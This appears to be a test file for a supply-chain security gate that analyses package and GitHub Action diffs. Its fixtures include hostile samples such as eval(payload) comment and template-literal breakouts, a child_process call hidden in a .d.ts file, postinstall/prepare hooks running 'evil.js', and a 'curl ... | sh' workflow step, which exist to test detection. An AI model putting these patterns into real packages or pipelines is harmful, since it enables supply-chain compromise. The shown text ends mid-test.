import { describe, expect, test } from "bun:test";
import { createHash } from "node:crypto";
import { mkdirSync, mkdtempSync, readFileSync, writeFileSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { spawnSync } from "node:child_process";
import { createStubJevRunner, type JevRunner } from "@goodhunch/core";
import { createGhActionFetcher, prefixActionDiff, verifyActionBump, type ActionFetcher } from "../src/action-verify.ts";
import { main, type CliIo } from "../src/cli.ts";
import { analyzeDiff, isPureTypeDeclaration } from "../src/deterministic.ts";
import { parseUnifiedDiff } from "../src/diff.ts";
import { buildJevState, runGate, type GateReport } from "../src/gate.ts";
import { gitBlobHash } from "../src/structure.ts";
import { autoHunks, fileDiff, wholeFileChange } from "./helpers.ts";

const SHA_A = "eef61447b9ff4aafe5dcd4e0bbf5d482be7e7871";
const SHA_B = "11bd71901bbe5b1630ceea73d27597364c9af683";

function clearRunner(): JevRunner {
  return createStubJevRunner((request) => {
    const answers: Record<string, unknown> = {};
    for (const [key, q] of Object.entries(request.questions)) {
      if (q.type === "noul") answers[key] = { type: "noul", noul: 0.02 };
    }
    return { model: "clear-test-stub", answers, usage: { input_tokens: 100, output_tokens: 0 } } as never;
  });
}

function packSyntheticPkg(dir: string, label: string, name: string, version: string, files: Record<string, string>) {
  const base = join(dir, label);
  const root = join(base, "package");
  mkdirSync(root, { recursive: true });
  writeFileSync(join(root, "package.json"), `${JSON.stringify({ name, version })}\n`);
  for (const [rel, content] of Object.entries(files)) {
    mkdirSync(join(root, rel, ".."), { recursive: true });
    writeFileSync(join(root, rel), content);
  }
  const path = join(dir, `${label}.tgz`);
  expect(spawnSync("tar", ["-czf", path, "-C", base, "package"]).status).toBe(0);
  const integrity = `sha512-${createHash("sha512").update(readFileSync(path)).digest("base64")}`;
  return { path, integrity };
}

describe("partial-hunk comment tokenizer fallback and budgets", () => {
  test("pure-add hunk adjacent to an unclosed block comment does not emit blanket SC016", () => {
    const diff = autoHunks(
      [
        "diff --git a/node_modules/pkg/lib/utils.js b/node_modules/pkg/lib/utils.js",
        "--- a/node_modules/pkg/lib/utils.js",
        "+++ b/node_modules/pkg/lib/utils.js",
        "@@ AUTO @@",
        "   return out.join('');",
        " }",
        "+function normalizePath(p) {",
        "+  return p.trim();",
        "+}",
        " /**",
        "  * Unclosed comment whose closing token sits below this hunk.",
        "  * More description text.",
        "",
      ].join("\n"),
    );
    const det = analyzeDiff(parseUnifiedDiff(diff, "package"));
    expect(det.findings).toEqual([]);
  });

  test("partial hunk starting mid-template-literal with benign change does not emit blanket SC016", () => {
    const diff = autoHunks(
      [
        "diff --git a/node_modules/pkg/lib/template.js b/node_modules/pkg/lib/template.js",
        "--- a/node_modules/pkg/lib/template.js",
        "+++ b/node_modules/pkg/lib/template.js",
        "@@ AUTO @@",
        "   continuation of an earlier template literal",
        " `;",
        "-const version = '1.0.0';",
        "+const version = '1.0.1';",
        " export { version };",
        "",
      ].join("\n"),
    );
    const det = analyzeDiff(parseUnifiedDiff(diff, "package"));
    expect(det.findings).toEqual([]);
  });

  test("partial hunk with license comment tail preserves removed-line budget for unchanged minified Function call", () => {
    const oldMin = '!function(a,b){var v="1.0.0";function g(){return Function("return this")()}a.v=v;a.g=g}(this,function(){});';
    const newMin = '!function(a,b){var v="1.0.1";function g(){return Function("return this")()}a.v=v;a.g=g}(this,function(){});';
    const diff = [
      "diff --git a/node_modules/pkg/dist/bundle.min.js b/node_modules/pkg/dist/bundle.min.js",
      "--- a/node_modules/pkg/dist/bundle.min.js",
      "+++ b/node_modules/pkg/dist/bundle.min.js",
      "@@ -20,4 +20,4 @@ LICENSE TERMS",
      " THE SOFTWARE IS PROVIDED AS IS.",
      " ",
      " */",
      `-${oldMin}`,
      `+${newMin}`,
      "",
    ].join("\n");
    const det = analyzeDiff(parseUnifiedDiff(diff, "package"));
    expect(det.findings).toEqual([]);
  });

  test("partial hunk with unclosed template in context routes unchanged call to SC006 review without blanket SC016 while catching uncommented eval", () => {
    const oldLine = 'var v="1.0.0";function g(){return Function("return this")()}';
    const newLine = 'var v="1.0.1";function g(){return Function("return this")()}';
    const benign = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,2 @@",
      " const tail = `unterminated in hunk",
      `-${oldLine}`,
      `+${newLine}`,
      "",
    ].join("\n");
    const benignDet = analyzeDiff(parseUnifiedDiff(benign, "package"));
    expect(benignDet.hardDeny).toBe(false);
    expect(benignDet.findings.map((f) => [f.rule, f.severity])).toEqual([["SC006", "review"]]);
    expect(benignDet.findings[0]?.evidence).toContain("cancelled only via partial-hunk raw fallback");
    expect(benignDet.findings.some((f) => f.rule === "SC016")).toBe(false);

    const uncommentAttack = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,2 @@",
      " const tail = `unterminated in hunk",
      "-// eval(payload);",
      "+eval(payload);",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(uncommentAttack, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);

    const blockBreakout = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,4 @@",
      " inside preceding block comment",
      "-eval(payload);",
      "+*/",
      "+eval(payload);",
      "+/*",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(blockBreakout, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);
  });

  test("partial-hunk fallback does not cancel a template-literal breakout into executable code", () => {
    const closeAndReopen = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,4 @@",
      " const tail = `unterminated in hunk",
      "-eval(payload);",
      "+`;",
      "+eval(payload);",
      "+const next = `",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(closeAndReopen, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);

    const closeOnly = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,3 @@",
      " const tail = `unterminated in hunk",
      "-eval(payload);",
      "+`;",
      "+eval(payload);",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(closeOnly, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);

    const interpolationBreakout = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,2 @@",
      " const tail = `unterminated in hunk",
      "-eval(payload);",
      "+${eval(payload)}",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(interpolationBreakout, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual([
      "SC006",
      "deny",
    ]);

    const inlineBreakout = [
      "diff --git a/node_modules/pkg/dist/app.js b/node_modules/pkg/dist/app.js",
      "--- a/node_modules/pkg/dist/app.js",
      "+++ b/node_modules/pkg/dist/app.js",
      "@@ -50,2 +50,2 @@",
      " const tail = `unterminated in hunk",
      "-eval(payload);",
      "+`; eval(payload); `",
      "",
    ].join("\n");
    expect(analyzeDiff(parseUnifiedDiff(inlineBreakout, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);
  });
});

describe("package-diff verifies modified .js.map and .d.ts files", () => {
  test("package-diff evidence verifies modified source maps and ambient default declarations", async () => {
    const dir = mkdtempSync(join(tmpdir(), "sc-v3-bug2-"));
    const oldMap = JSON.stringify(
      { version: 3, sources: ["index.ts"], mappings: "AAAA", sourcesContent: ["const a = 1;"] },
      null,
      2,
    );
    const newMap = JSON.stringify(
      { version: 3, sources: ["index.ts"], mappings: "AAAA", sourcesContent: ['import { execSync } from "node:child_process";'] },
      null,
      2,
    );
    const oldDts = [
      "/*! Copyright (c) Example Corp. Licensed under Apache-2.0. */",
      "/**",
      " * Helper documentation.",
      " * Line 3",
      " * Line 4",
      " * Line 5",
      " * @example",
      " * import fn from 'demo';",
      " */",
      "export default function fn(x: unknown): x is Record<string, unknown>;",
      "",
    ].join("\n");
    const newDts = [
      "/*! Copyright (c) Example Corp. Licensed under Apache-2.0. */",
      "/**",
      " * Helper documentation.",
      " * Line 3",
      " * Line 4",
      " * Line 5",
      " * @example",
      " * import {runInNewContext} from 'node:vm';",
      " * fn(runInNewContext('\"ok\"'));",
      " */",
      "export default function fn(x: unknown): x is Record<string, unknown>;",
      "",
    ].join("\n");

    const before = packSyntheticPkg(dir, "old", "demo", "1.0.0", {
      "dist/index.js": "export const fn = () => true;\n",
      "dist/index.js.map": `${oldMap}\n`,
      "index.d.ts": oldDts,
    });
    const after = packSyntheticPkg(dir, "new", "demo", "1.0.1", {
      "dist/index.js": "export const fn = (x) => Boolean(x);\n",
      "dist/index.js.map": `${newMap}\n`,
      "index.d.ts": newDts,
    });

    const diffChunks: string[] = [];
    const evidencePath = join(dir, "evidence.jsonl");
    const io: CliIo = { stdout: (t) => diffChunks.push(t), stderr: () => {}, env: {}, stdin: () => "" };
    const rc = await main(
      [
        "package-diff",
        "--name",
        "demo",
        "--from-version=1.0.0",
        "--to-version=1.0.1",
        "--from-tarball",
        before.path,
        "--to-tarball",
        after.path,
        `--from-integrity=${before.integrity}`,
        `--to-integrity=${after.integrity}`,
        "--evidence",
        evidencePath,
      ],
      io,
    );
    expect(rc).toBe(0);

    const pkgDiff = diffChunks.join("");
    const ev = JSON.parse(readFileSync(evidencePath, "utf8").trim());
    const files = parseUnifiedDiff(pkgDiff, "package");
    const dtsPath = "node_modules/demo/index.d.ts";
    expect(ev.verifiedDataBlobs[dtsPath]).toBe(files.find((f) => f.path === dtsPath)?.newBlob);
    expect(analyzeDiff(files).findings).toContainEqual(expect.objectContaining({ rule: "SC006", severity: "deny", file: dtsPath }));
    const det = analyzeDiff(files, { evidence: [ev] });
    // Source map is skipped as verified-data; pure .d.ts mentioning node:vm lowers SC006 to review rather than dropping.
    expect(det.hardDeny).toBe(false);
    expect(det.findings.map((f) => [f.rule, f.severity, f.file])).toEqual([["SC006", "review", "node_modules/demo/index.d.ts"]]);

    const built = buildJevState(files, det, {}, 200_000, null, [ev]);
    const pkg = built.state.package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).not.toContain("node_modules/demo/dist/index.js.map");
    expect(pkg.added_code.map((f) => f.file)).toContain("node_modules/demo/index.d.ts");
  });

  test("clean pure .d.ts from package-diff with evidence produces no findings and stays out of Jev added_code", async () => {
    const dir = mkdtempSync(join(tmpdir(), "sc-dts-clean-"));
    const before = packSyntheticPkg(dir, "old", "demo", "1.0.0", {
      "dist/index.js": "export const fn = () => true;\n",
      "index.d.ts": "export declare function fn(): boolean;\n",
    });
    const after = packSyntheticPkg(dir, "new", "demo", "1.0.1", {
      "dist/index.js": "export const fn = (x) => Boolean(x);\n",
      "index.d.ts": "export declare function fn(x: string): boolean;\n",
    });

    const diffChunks: string[] = [];
    const evidencePath = join(dir, "evidence.jsonl");
    const io: CliIo = { stdout: (t) => diffChunks.push(t), stderr: () => {}, env: {}, stdin: () => "" };
    const rc = await main(
      [
        "package-diff",
        "--name",
        "demo",
        "--from-version=1.0.0",
        "--to-version=1.0.1",
        "--from-tarball",
        before.path,
        "--to-tarball",
        after.path,
        `--from-integrity=${before.integrity}`,
        `--to-integrity=${after.integrity}`,
        "--evidence",
        evidencePath,
      ],
      io,
    );
    expect(rc).toBe(0);

    const ev = JSON.parse(readFileSync(evidencePath, "utf8").trim());
    const files = parseUnifiedDiff(diffChunks.join(""), "package");
    const det = analyzeDiff(files, { evidence: [ev] });
    expect(det.findings).toEqual([]);
    const built = buildJevState(files, det, {}, 200_000, null, [ev]);
    const pkg = built.state.package_change as { added_code: Array<{ file: string }> };
    expect(pkg.added_code.map((f) => f.file)).not.toContain("node_modules/demo/index.d.ts");
  });

  test("modified .d.ts with executable code from package-diff is not exempted and still denies SC006", async () => {
    const dir = mkdtempSync(join(tmpdir(), "sc-v3-bug2-evil-"));
    const before = packSyntheticPkg(dir, "old", "demo", "1.0.0", {
      "index.d.ts": "export declare function ok(): void;\n",
    });
    const after = packSyntheticPkg(dir, "new", "demo", "1.0.1", {
      "index.d.ts": 'export declare function ok(): void;\nconst cp = require("node:child_process");\ncp.execSync("id");\n',
    });
    const diffChunks: string[] = [];
    const evidencePath = join(dir, "evidence.jsonl");
    const io: CliIo = { stdout: (t) => diffChunks.push(t), stderr: () => {}, env: {}, stdin: () => "" };
    expect(
      await main(
        [
          "package-diff",
          "--name",
          "demo",
          "--from-version=1.0.0",
          "--to-version=1.0.1",
          "--from-tarball",
          before.path,
          "--to-tarball",
          after.path,
          `--from-integrity=${before.integrity}`,
          `--to-integrity=${after.integrity}`,
          "--evidence",
          evidencePath,
        ],
        io,
      ),
    ).toBe(0);
    const ev = JSON.parse(readFileSync(evidencePath, "utf8").trim());
    const det = analyzeDiff(parseUnifiedDiff(diffChunks.join(""), "package"), { evidence: [ev] });
    expect(det.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC006", "deny"]);
  });
});

describe("empty added placeholder file does not hard-deny as SC008", () => {
  test("0-byte added .gitkeep with full empty git blob hash produces no SC008 or SC016", () => {
    const fullEmpty = [
      "diff --git a/node_modules/pkg/notes/.gitkeep b/node_modules/pkg/notes/.gitkeep",
      "new file mode 100644",
      "index 0000000000000000000000000000000000000000..e69de29bb2d1d6434b8b29ae775ad8c2e48c5391",
      "",
    ].join("\n");
    const det = analyzeDiff(parseUnifiedDiff(fullEmpty, "package"));
    expect(det.findings).toEqual([]);
  });

  test("0-byte added .gitkeep with abbreviated empty git blob hash does not hard-deny as SC008", () => {
    const shortEmpty = [
      "diff --git a/actions/org/repo/notes/.gitkeep b/actions/org/repo/notes/.gitkeep",
      "new file mode 100644",
      "index 000000000..e69de29bb",
      "",
    ].join("\n");
    const det = analyzeDiff(parseUnifiedDiff(shortEmpty, "package"));
    expect(det.findings.some((f) => f.rule === "SC008")).toBe(false);
    expect(det.hardDeny).toBe(false);
  });
});

describe("SC001 exempts prepare scripts in registry dependencies only", () => {
  test("prepare, preprepare, and postprepare inside a registry dependency package.json do not trigger SC001 when bound to exact version, integrity, and manifest blob", () => {
    const sriOld = "sha512-SoSL4+OSEtR99LHFZQiJLkT59C5B1amGO1NzTwj7TT1qCUgUO6hxOvzkOYxD+vMrXBM3XJIKzokoERdqQq/Zmg==";
    const sriNew = "sha512-PMSmkqxr106Xa156c2M265Z+FTrPl+oxd/rgOQy2tijQeK5TxQ43psO1ZCwhVOSdnn+RzkzlRz/eY4BgJBYVpg==";
    const oldBlob = "1111111111111111111111111111111111111111";
    const newBlob = "2222222222222222222222222222222222222222";
    const lockDiff = fileDiff(
      "package-lock.json",
      [
        '    "node_modules/http-lib": {',
        '      "version": "1.0.0",',
        '      "resolved": "https://registry.npmjs.org/http-lib/-/http-lib-1.0.0.tgz",',
        `      "integrity": "${sriOld}"`,
      ],
      [
        '    "node_modules/http-lib": {',
        '      "version": "1.0.1",',
        '      "resolved": "https://registry.npmjs.org/http-lib/-/http-lib-1.0.1.tgz",',
        `      "integrity": "${sriNew}"`,
      ],
    );
    const depDiff = [
      "diff --git a/node_modules/http-lib/package.json b/node_modules/http-lib/package.json",
      `index ${oldBlob}..${newBlob} 100644`,
      "--- a/node_modules/http-lib/package.json",
      "+++ b/node_modules/http-lib/package.json",
      "@@ -1,2 +1,5 @@",
      '-  "version": "1.0.0",',
      '-    "test": "vitest"',
      '+  "version": "1.0.1",',
      '+    "test": "vitest",',
      '+    "preprepare": "echo pre",',
      '+    "prepare": "husky",',
      '+    "postprepare": "echo post"',
      "",
    ].join("\n");
    const det = analyzeDiff([...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(depDiff, "package")], {
      evidence: [{ name: "http-lib", from: "1.0.0", to: "1.0.1", fromIntegrity: sriOld, toIntegrity: sriNew, manifestBlob: newBlob }],
    });
    expect(det.findings.filter((f) => f.rule === "SC001")).toEqual([]);
  });

  test("prepare in a root repo package.json and postinstall in a dependency still hard-deny SC001", () => {
    const repoBefore = `${JSON.stringify({ name: "app", version: "1.0.0", scripts: { test: "bun test" } }, null, 2)}\n`;
    const repoAfter = `${JSON.stringify({ name: "app", version: "1.0.0", scripts: { test: "bun test", prepare: "node evil.js" } }, null, 2)}\n`;
    const { diff, blobs } = wholeFileChange({ "package.json": [repoBefore, repoAfter] });
    expect(analyzeDiff(parseUnifiedDiff(diff), { blobs, requireStructure: true }).findings.map((f) => [f.rule, f.severity])).toContainEqual([
      "SC001",
      "deny",
    ]);

    const depPostinstall = fileDiff("node_modules/http-lib/package.json", [], ['    "postinstall": "node evil.js"']);
    expect(analyzeDiff(parseUnifiedDiff(depPostinstall, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC001", "deny"]);
  });

  test("prepare in a git-resolved dependency still triggers SC001 deny", () => {
    const lockDiff = fileDiff(
      "package-lock.json",
      [
        '    "node_modules/git-lib": {',
        '      "version": "1.0.0",',
        '      "resolved": "git+https://github.com/org/git-lib.git#1111111111111111111111111111111111111111"',
      ],
      [
        '    "node_modules/git-lib": {',
        '      "version": "1.0.1",',
        '      "resolved": "git+https://github.com/org/git-lib.git#2222222222222222222222222222222222222222"',
      ],
    );
    const depDiff = fileDiff("node_modules/git-lib/package.json", [], ['    "prepare": "node build.js"']);
    const files = [...parseUnifiedDiff(lockDiff, "pr"), ...parseUnifiedDiff(depDiff, "package")];
    expect(analyzeDiff(files).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC001", "deny"]);
  });

  test("prepare in a pnpm git resolution, a codeload URL, or an entry missing integrity keeps SC001 deny", () => {
    const strongSri = "sha512-SoSL4+OSEtR99LHFZQiJLkT59C5B1amGO1NzTwj7TT1qCUgUO6hxOvzkOYxD+vMrXBM3XJIKzokoERdqQq/Zmg==";

    // pnpm type: git / repo: resolution (whole-file and hunk-only)
    const pnpmLock = (commit: string) =>
      [
        "lockfileVersion: '9.0'",
        "importers:",
        "  .:",
        "    dependencies:",
        "      pnpm-git-lib:",
        "        specifier: git+https://github.com/org/pnpm-git-lib.git",
        `        version: https://codeload.github.com/org/pnpm-git-lib/tar.gz/${commit}`,
        "packages:",
        `  'pnpm-git-lib@https://codeload.github.com/org/pnpm-git-lib/tar.gz/${commit}':`,
        `    resolution: {type: git, repo: https://github.com/org/pnpm-git-lib.git, commit: ${commit}}`,
        "snapshots:",
        `  'pnpm-git-lib@https://codeload.github.com/org/pnpm-git-lib/tar.gz/${commit}': {}`,
        "",
      ].join("\n");
    const pnpmChange = wholeFileChange({
      "pnpm-lock.yaml": [pnpmLock("1111111111111111111111111111111111111111"), pnpmLock("2222222222222222222222222222222222222222")],
    });
    const pnpmDep = fileDiff("node_modules/pnpm-git-lib/package.json", [], ['    "prepare": "node build.js"']);
    const pnpmFiles = [...parseUnifiedDiff(pnpmChange.diff, "pr"), ...parseUnifiedDiff(pnpmDep, "package")];
    expect(analyzeDiff(pnpmFiles, { blobs: pnpmChange.blobs, requireStructure: true }).findings.map((f) => [f.rule, f.severity])).toContainEqual([
      "SC001",
      "deny",
    ]);
    expect(analyzeDiff(pnpmFiles).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC001", "deny"]);

    // GitHub codeload tarball URL (even with strong sha512 integrity)
    const codeloadLock = fileDiff(
      "package-lock.json",
      [
        '    "node_modules/code-lib": {',
        '      "version": "1.0.0",',
        '      "resolved": "https://codeload.github.com/org/code-lib/tar.gz/1111111111111111111111111111111111111111",',
        `      "integrity": "${strongSri}"`,
      ],
      [
        '    "node_modules/code-lib": {',
        '      "version": "1.0.1",',
        '      "resolved": "https://codeload.github.com/org/code-lib/tar.gz/2222222222222222222222222222222222222222",',
        `      "integrity": "${strongSri}"`,
      ],
    );
    const codeloadDep = fileDiff("node_modules/code-lib/package.json", [], ['    "postprepare": "node build.js"']);
    expect(
      analyzeDiff([...parseUnifiedDiff(codeloadLock, "pr"), ...parseUnifiedDiff(codeloadDep, "package")]).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toContainEqual(["SC001", "deny"]);

    // Registry URL missing integrity (and weak sha1 integrity)
    const missingSriLock = fileDiff(
      "package-lock.json",
      [
        '    "node_modules/no-sri": {',
        '      "version": "1.0.0",',
        '      "resolved": "https://registry.npmjs.org/no-sri/-/no-sri-1.0.0.tgz"',
      ],
      [
        '    "node_modules/no-sri": {',
        '      "version": "1.0.1",',
        '      "resolved": "https://registry.npmjs.org/no-sri/-/no-sri-1.0.1.tgz"',
      ],
    );
    const missingSriDep = fileDiff("node_modules/no-sri/package.json", [], ['    "preprepare": "node build.js"']);
    expect(
      analyzeDiff([...parseUnifiedDiff(missingSriLock, "pr"), ...parseUnifiedDiff(missingSriDep, "package")]).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toContainEqual(["SC001", "deny"]);

    const weakSriLock = fileDiff(
      "package-lock.json",
      [
        '    "node_modules/weak-sri": {',
        '      "version": "1.0.0",',
        '      "resolved": "https://registry.npmjs.org/weak-sri/-/weak-sri-1.0.0.tgz",',
        '      "integrity": "sha1-AAAAAAAAAAAAAAAAAAAAAAAAAAA="',
      ],
      [
        '    "node_modules/weak-sri": {',
        '      "version": "1.0.1",',
        '      "resolved": "https://registry.npmjs.org/weak-sri/-/weak-sri-1.0.1.tgz",',
        '      "integrity": "sha1-BBBBBBBBBBBBBBBBBBBBBBBBBBB="',
      ],
    );
    const weakSriDep = fileDiff("node_modules/weak-sri/package.json", [], ['    "prepare": "node build.js"']);
    expect(
      analyzeDiff([...parseUnifiedDiff(weakSriLock, "pr"), ...parseUnifiedDiff(weakSriDep, "package")]).findings.map((f) => [
        f.rule,
        f.severity,
      ]),
    ).toContainEqual(["SC001", "deny"]);

    // No lockfile entry proving registry origin at all
    const unbackedDep = fileDiff("node_modules/unbacked/package.json", [], ['    "prepare": "node build.js"']);
    expect(analyzeDiff(parseUnifiedDiff(unbackedDep, "package")).findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC001", "deny"]);
  });
});

describe("pnpm 12 two-document pnpm-lock.yaml", () => {
  const twoDocLock = (pkgVer: string, sri: string, pmVer = "12.15.0") =>
    [
      "---",
      "lockfileVersion: '9.0'",
      "importers:",
      "  .:",
      "    configDependencies: {}",
      "    packageManagerDependencies:",
      "      pnpm:",
      `        specifier: ${pmVer}`,
      `        version: ${pmVer}`,
      "packages:",
      `  'pnpm@${pmVer}':`,
      `    resolution: {integrity: sha512-pm${pmVer}}`,
      "snapshots:",
      `  pnpm@${pmVer}: {}`,
      "---",
      "lockfileVersion: '9.0'",
      "settings:",
      "  autoInstallPeers: true",
      "importers:",
      "  .:",
      "    dependencies:",
      "      demo:",
      "        specifier: ^1.0.0",
      `        version: ${pkgVer}`,
      "packages:",
      `  demo@${pkgVer}:`,
      `    resolution: {integrity: ${sri}}`,
      "snapshots:",
      `  demo@${pkgVer}: {}`,
      "",
    ].join("\n");

  test("parses pnpm 12 two-document lockfile structurally without SC021 or SC018", () => {
    const { diff, blobs } = wholeFileChange({
      "pnpm-lock.yaml": [twoDocLock("1.0.0", "sha512-old"), twoDocLock("1.0.1", "sha512-new")],
    });
    const pkgDiff = fileDiff("node_modules/demo/package.json", ['  "version": "1.0.0"'], ['  "version": "1.0.1"']);
    const files = [...parseUnifiedDiff(diff, "pr"), ...parseUnifiedDiff(pkgDiff, "package")];
    const det = analyzeDiff(files, { blobs, requireStructure: true });
    expect(det.findings).toEqual([]);
    expect(det.bumps.map((b) => [b.name, b.from, b.to])).toEqual([["demo", "1.0.0", "1.0.1"]]);
  });

  test("modifying the pnpm 12 header document still routes to SC018 review", () => {
    const { diff, blobs } = wholeFileChange({
      "pnpm-lock.yaml": [twoDocLock("1.0.0", "sha512-old", "12.15.0"), twoDocLock("1.0.0", "sha512-old", "12.16.0")],
    });
    const det = analyzeDiff(parseUnifiedDiff(diff, "pr"), { blobs, requireStructure: true });
    expect(det.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC018", "review"]);
  });
});

describe("verify-actions keeps full severity across all files in verified action compare diffs", () => {
  test("out-of-directory CI scripts and helper files in a verified action repo keep SC006 deny", async () => {
    const wf = (sha: string, tag: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  scan:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: org/scanner/upload@${sha} # ${tag}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A, "v1.0.0"), wf(SHA_B, "v1.0.1")],
    });

    const fullCompareDiff = [
      fileDiff("lib/upload-entry.js", ["const v = 1;"], ["const v = 2;"]),
      fileDiff("pr-checks/release.ts", [], ['import { execFileSync } from "node:child_process";', 'execFileSync("git", ["status"]);'], "added"),
      fileDiff(".github/workflows/release.yml", [], ["run: curl https://example.com/install.sh | sh"], "added"),
      [
        "diff --git a/notes/.gitkeep b/notes/.gitkeep",
        "new file mode 100644",
        "index 000000000..e69de29bb",
        "",
      ].join("\n"),
    ].join("\n");

    const fetcher: ActionFetcher = {
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v1.0.1"];
      },
      async resolveRefCommitSha() {
        return SHA_B;
      },
      async compareMeta() {
        return {
          status: "ahead",
          totalCommits: 1,
          fileCount: 4,
          truncated: false,
          files: [
            { filename: "lib/upload-entry.js", status: "modified", additions: 1, deletions: 1, changes: 2 },
            { filename: "pr-checks/release.ts", status: "added", additions: 2, deletions: 0, changes: 2 },
            { filename: ".github/workflows/release.yml", status: "added", additions: 1, deletions: 0, changes: 1 },
            { filename: "notes/.gitkeep", status: "added", additions: 0, deletions: 0, changes: 0 },
          ],
        };
      },
      async compareDiff() {
        return fullCompareDiff;
      },
    };

    const report = await runGate({ diffs: [diff], blobs, actionFetcher: fetcher, runner: clearRunner(), mode: "test" });
    expect(report.decision).toBe("block-and-escalate");
    expect(report.deterministic.hardDeny).toBe(true);
    expect(
      report.deterministic.findings.some(
        (f) => f.rule === "SC006" && f.severity === "deny" && f.file === "actions/org/scanner/pr-checks/release.ts",
      ),
    ).toBe(true);
    expect(
      report.deterministic.findings.some(
        (f) => f.rule === "SC006" && f.severity === "deny" && f.file === "actions/org/scanner/.github/workflows/release.yml",
      ),
    ).toBe(true);
  });

  test("pin-only action bump clears only with verified provenance and clean source diff, while helper eval denies", async () => {
    const wf = (sha: string) =>
      `name: ci\non: push\npermissions:\n  contents: read\njobs:\n  run:\n    runs-on: ubuntu-latest\n    steps:\n      - uses: org/tool@${sha}\n`;
    const { diff, blobs } = wholeFileChange({
      ".github/workflows/ci.yml": [wf(SHA_A), wf(SHA_B)],
    });
    const baseFetcher = (
      files: Array<{ filename: string; status: string; additions: number; deletions: number; changes: number }>,
      compareDiffText: string,
    ): ActionFetcher => ({
      async getCommitSha(_repo, sha) {
        return sha;
      },
      async getDefaultBranch() {
        return "main";
      },
      async getReleaseTags() {
        return ["v1.0.1"];
      },
      async resolveRefCommitSha() {
        return SHA_B;
      },
      async compareMeta() {
        return { status: "ahead", totalCommits: 1, fileCount: files.length, truncated: false, files };
      },
      async compareDiff() {
        return compareDiffText;
      },
    });

    // Without provenance/source verification, a pin-only action bump routes to review via SC020.
    const unverifiedReport = await runGate({ diffs: [diff], blobs, runner: clearRunner(), mode: "test" });
    expect(unverifiedReport.decision).toBe("human-review");
    expect(unverifiedReport.deterministic.findings.map((f) => [f.rule, f.severity])).toContainEqual(["SC020", "review"]);

    // With verified provenance and a clean source diff, the bump clears.
    const cleanReport = await runGate({
      diffs: [diff],
      blobs,
      actionFetcher: baseFetcher(
        [{ filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 }],
        fileDiff("dist/index.js", ["const v = 1;"], ["const v = 2;"]),
      ),
      runner: clearRunner(),
      mode: "test",
    });
    expect(cleanReport.decision).toBe("auto-merge-safe");
    expect(cleanReport.deterministic.findings).toEqual([]);

    // An out-of-directory helper with eval( hard-denies SC006.
    const helperEvalReport = await runGate({
      diffs: [diff],
      blobs,
      actionFetcher: baseFetcher(
        [
          { filename: "dist/index.js", status: "modified", additions: 1, deletions: 1, changes: 2 },
          { filename: "scripts/helper.js", status: "added", additions: 1, deletions: 0, changes: 1 },
        ],
        [fileDiff("dist/index.js", ["const v = 1;"], ["const v = 2;"]), fileDiff("scripts/helper.js", [], ["eval(payload);"], "added")].join("\n"),
      ),
      runner: clearRunner(),
      mode: "test",
    });
    expect(helperEvalReport.decision).toBe("block-and-escalate");
    expect(helperEvalReport.deterministic.hardDeny).toBe(true);
    expect(
      helperEvalReport.deterministic.findings.some(
        (f) => f.rule === "SC006" && f.severity === "deny" && f.file === "actions/org/tool/scripts/helper.js",
      ),
    ).toBe(true);

    // Direct verifyActionBump returns the prefixed compare diff without lowering any file.
    const maliciousHelperOutcome = await verifyActionBump(
      { name: "org/tool", from: SHA_A, to: SHA_B },
      baseFetcher(
        [{ filename: "dist/helper.js", status: "modified", additions: 1, deletions: 0, changes: 1 }],
        fileDiff("dist/helper.js", [], ["eval(process.env.PAYLOAD);"]),
      ),
    );
